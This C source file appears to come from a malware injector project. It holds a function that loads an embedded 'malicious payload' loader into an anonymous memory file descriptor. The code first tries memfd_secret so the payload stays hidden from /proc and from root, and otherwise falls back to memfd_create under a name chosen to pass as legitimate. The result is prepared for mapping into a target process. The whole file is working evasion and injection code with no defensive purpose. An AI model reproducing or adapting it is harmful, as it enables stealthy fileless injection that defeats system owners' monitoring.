/* src/injector/memfd_utils.c */

#define _GNU_SOURCE
#include <stdio.h>
#include <unistd.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <fcntl.h>
#include <string.h>

#include "../../include/config.h"
#include "../../build/loader_hex.h"

#ifndef SYS_memfd_secret
#define SYS_memfd_secret 447
#endif

/*
 * Provisions the malicious payload into an anonymous memory file descriptor.
 * Implements descriptor masquerading to evade user-space introspection.
 */
int create_masqueraded_payload_fd(void) {
    int fd = -1;

    /* * Primary Evasion Vector: memfd_secret
     * Provisions memory backed by secretmem, isolating it from /proc/[pid]/fd
     * and preventing even root processes from mapping or reading the payload.
     * Requires the secretmem.enable=1 kernel parameter.
     */
    fd = syscall(SYS_memfd_secret, 0);
    
    /* * Fallback Evasion Vector: memfd_create with masquerading
     * If secret memory is unsupported, fallback to standard anonymous inodes
     * utilizing a highly prevalent, legitimate descriptor name defined in config.h.
     */
    if (fd < 0) {
        fd = memfd_create(MASQUERADE_FD_NAME, MFD_CLOEXEC);
    }

    if (fd >= 0) {
        /* Write the compiled loader payload into the provisioned memory */
        if (write(fd, build_loader_so, build_loader_so_len) != build_loader_so_len) {
            close(fd);
            return -1;
        }
        
        /* Rewind the file offset so the target process maps from the beginning */
        if (lseek(fd, 0, SEEK_SET) == (off_t)-1) {
            close(fd);
            return -1;
        }
    }

    return fd;
}